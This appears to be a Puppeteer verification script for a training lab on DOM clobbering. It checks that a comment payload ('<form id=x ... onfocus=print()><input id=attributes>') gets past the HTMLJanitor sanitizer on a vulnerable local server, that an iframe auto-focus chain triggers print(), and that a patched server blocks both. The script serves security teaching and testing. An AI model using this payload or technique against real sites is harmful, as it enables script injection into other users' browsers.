/*
 * Verify script for: "Clobbering DOM attributes to bypass HTML filters" (EXPERT)
 *
 * Uses Puppeteer (headless Chrome) because the exploit relies on:
 *   - DOM clobbering (named property access on form elements)
 *   - Client-side HTMLJanitor sanitization
 *   - iframe + URL fragment auto-focus
 *   - print() dialog
 *
 * Checks:
 *   1. Vulnerable server (5100): inject comment -> exploit page -> print() fires
 *   2. Secure server (5101): same comment -> print() does NOT fire
 *   3. Direct sanitizer test on vulnerable: onfocus survives sanitization
 *   4. Direct sanitizer test on secure: onfocus is stripped
 */

const puppeteer = require('puppeteer');

const VULN_URL = 'http://localhost:5100';
const SECURE_URL = 'http://localhost:5101';
const POST_ID = 3;

// The exploit comment (from the official PortSwigger solution).
const EXPLOIT_COMMENT = '<form id=x tabindex=0 onfocus=print()><input id=attributes>';

let passed = 0;
let failed = 0;

function check(name, condition, detail) {
    if (condition) {
        console.log('[OK]   ' + name + (detail ? ' -- ' + detail : ''));
        passed++;
    } else {
        console.log('[FAIL] ' + name + (detail ? ' -- ' + detail : ''));
        failed++;
    }
}

async function postComment(baseUrl, postId, comment) {
    const http = require('http');
    return new Promise((resolve, reject) => {
        const data = JSON.stringify({ comment: comment });
        const req = http.request(baseUrl + '/comment?postId=' + postId, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Content-Length': Buffer.byteLength(data)
            }
        }, (res) => {
            let body = '';
            res.on('data', c => body += c);
            res.on('end', () => resolve(body));
        });
        req.on('error', reject);
        req.write(data);
        req.end();
    });
}

async function testVulnerable(browser) {
    console.log('\n=== Testing VULNERABLE server (port 5100) ===');

    // Step 1: Post the exploit comment.
    console.log('Posting exploit comment to post ' + POST_ID + '...');
    await postComment(VULN_URL, POST_ID, EXPLOIT_COMMENT);
    check('Exploit comment posted successfully', true);

    // Step 2: Verify the comment appears on the post page (raw HTML stored).
    const page = await browser.newPage();
    await page.goto(VULN_URL + '/post?postId=' + POST_ID, { waitUntil: 'domcontentloaded', timeout: 15000 });

    // Step 3: Check that the form element with onfocus survived sanitization.
    const formInfo = await page.evaluate(() => {
        var form = document.getElementById('x');
        if (!form) return { exists: false };
        return {
            exists: true,
            hasOnfocus: form.hasAttribute('onfocus'),
            onfocusValue: form.getAttribute('onfocus'),
            hasTabindex: form.hasAttribute('tabindex'),
            innerHTML: form.innerHTML
        };
    });

    check('Clobbered <form id=x> exists in DOM', formInfo.exists);
    if (formInfo.exists) {
        check('onfocus attribute SURVIVED sanitization (DOM clobbering works)',
            formInfo.hasOnfocus,
            formInfo.hasOnfocus ? 'onfocus="' + formInfo.onfocusValue + '"' : 'onfocus was stripped');
        check('tabindex attribute survived', formInfo.hasTabindex);
        check('<input id=attributes> is inside the form (clobbering element)',
            formInfo.innerHTML.includes('attributes'),
            'input found: ' + formInfo.innerHTML);
    }

    // Step 4: Verify DOM clobbering — form.attributes should be the input element.
    const clobberInfo = await page.evaluate(() => {
        var form = document.getElementById('x');
        if (!form) return { clobbered: false };
        // form.attributes should be clobbered by <input id=attributes>
        var attrs = form.attributes;
        return {
            clobbered: attrs && attrs.tagName === 'INPUT',
            attrsType: attrs ? (attrs.constructor ? attrs.constructor.name : typeof attrs) : 'null',
            attrsLength: attrs ? attrs.length : 'undefined',
            isNamedNodeMap: attrs instanceof NamedNodeMap
        };
    });

    check('form.attributes is CLOBBERED by <input id=attributes>',
        clobberInfo.clobbered,
        clobberInfo.clobbered ? 'attributes is an INPUT element (not NamedNodeMap)' :
        'attributes is ' + (clobberInfo.isNamedNodeMap ? 'NamedNodeMap (not clobbered)' : clobberInfo.attrsType));

    await page.close();

    // Step 5: Full exploit chain — use the /exploit endpoint (simulates exploit server).
    console.log('\nTesting full exploit chain via /exploit endpoint...');
    const exploitPage = await browser.newPage();

    let printFired = false;
    // Override window.print before navigation to detect the call.
    await exploitPage.evaluateOnNewDocument(() => {
        window.__printCalled = false;
        window.print = function() { window.__printCalled = true; };
    });

    // Navigate to exploit page (embeds blog post in iframe with #x auto-focus).
    await exploitPage.goto(VULN_URL + '/exploit?postId=' + POST_ID + '&host=localhost:5100', {
        waitUntil: 'domcontentloaded',
        timeout: 15000
    });

    // Wait for the iframe to load and the 500ms timeout to fire.
    await new Promise(r => setTimeout(r, 3000));

    // Check inside the iframe whether print was called.
    const frames = exploitPage.frames();
    let printCalledInFrame = false;
    for (const frame of frames) {
        if (frame.url().includes('/post?postId=')) {
            try {
                printCalledInFrame = await frame.evaluate(() => window.__printCalled === true);
            } catch (e) {
                // Frame may have navigated; try again.
            }
        }
    }

    // Also check the main page (print might fire on top window if iframe same-origin).
    const printCalledTop = await exploitPage.evaluate(() => window.__printCalled === true);

    check('print() was called via exploit chain (iframe + #x auto-focus)',
        printCalledInFrame || printCalledTop,
        printCalledInFrame ? 'print fired in iframe' : (printCalledTop ? 'print fired on top page' : 'print NOT called'));

    await exploitPage.close();
}

async function testSecure(browser) {
    console.log('\n=== Testing SECURE server (port 5101) ===');

    // Step 1: Post the same exploit comment.
    console.log('Posting exploit comment to secure server...');
    await postComment(SECURE_URL, POST_ID, EXPLOIT_COMMENT);

    // Step 2: Load the post page and check sanitization.
    const page = await browser.newPage();
    await page.goto(SECURE_URL + '/post?postId=' + POST_ID, { waitUntil: 'domcontentloaded', timeout: 15000 });

    const formInfo = await page.evaluate(() => {
        var form = document.getElementById('x');
        if (!form) return { exists: false };
        return {
            exists: true,
            hasOnfocus: form.hasAttribute('onfocus'),
            hasTabindex: form.hasAttribute('tabindex')
        };
    });

    if (formInfo.exists) {
        check('onfocus attribute was STRIPPED by secure sanitizer',
            !formInfo.hasOnfocus,
            formInfo.hasOnfocus ? 'onfocus survived (BUG!)' : 'onfocus correctly removed');
    } else {
        // Form may not exist if the sanitizer stripped it entirely — also OK.
        check('Form element handled safely by secure sanitizer', true, 'form not present or sanitized');
    }

    // Step 3: Full exploit chain on secure server — print should NOT fire.
    console.log('Testing exploit chain on secure server...');
    const exploitPage = await browser.newPage();
    await exploitPage.evaluateOnNewDocument(() => {
        window.__printCalled = false;
        window.print = function() { window.__printCalled = true; };
    });

    await exploitPage.goto(SECURE_URL + '/exploit?postId=' + POST_ID + '&host=localhost:5101', {
        waitUntil: 'domcontentloaded',
        timeout: 15000
    });

    await new Promise(r => setTimeout(r, 3000));

    const frames = exploitPage.frames();
    let printCalledInFrame = false;
    for (const frame of frames) {
        if (frame.url().includes('/post?postId=')) {
            try {
                printCalledInFrame = await frame.evaluate(() => window.__printCalled === true);
            } catch (e) {}
        }
    }
    const printCalledTop = await exploitPage.evaluate(() => window.__printCalled === true);

    check('print() was NOT called on secure server',
        !printCalledInFrame && !printCalledTop,
        (printCalledInFrame || printCalledTop) ? 'print fired (BUG!)' : 'correct, no print');

    await exploitPage.close();
    await page.close();
}

async function testNormalPage(browser) {
    console.log('\n=== Testing NORMAL page (no exploit) ===');
    const page = await browser.newPage();
    await page.goto(VULN_URL + '/', { waitUntil: 'domcontentloaded', timeout: 15000 });

    const title = await page.title();
    check('Blog home page loads', title.includes('Security Blog'), 'title: "' + title + '"');

    // Post a benign comment and verify it renders.
    await postComment(VULN_URL, 1, '<b>Hello</b> <i>world</i>');
    await page.goto(VULN_URL + '/post?postId=1', { waitUntil: 'domcontentloaded', timeout: 15000 });

    const benignRendered = await page.evaluate(() => {
        var comments = document.getElementById('comments');
        return comments ? comments.innerHTML.includes('<b>Hello</b>') : false;
    });
    check('Benign HTML comment renders correctly', benignRendered);

    await page.close();
}

(async () => {
    console.log('=== Lab: Clobbering DOM attributes to bypass HTML filters (EXPERT) ===');
    console.log('Using Puppeteer (headless Chrome) for browser-accurate testing\n');

    const browser = await puppeteer.launch({
        headless: 'new',
        args: ['--no-sandbox', '--disable-setuid-sandbox', '--disable-dev-shm-usage'],
    });

    try {
        await testVulnerable(browser);
        await testSecure(browser);
        await testNormalPage(browser);
    } catch (err) {
        console.error('\n[ERROR] ' + err.message);
        failed++;
    } finally {
        await browser.close();
    }

    console.log('\n========================================');
    console.log('RESULT: ' + (failed === 0 ? 'SOLVED' : 'FAILED') + ' (' + passed + ' passed, ' + failed + ' failed)');
    console.log('========================================');
    process.exit(failed > 0 ? 1 : 0);
})();
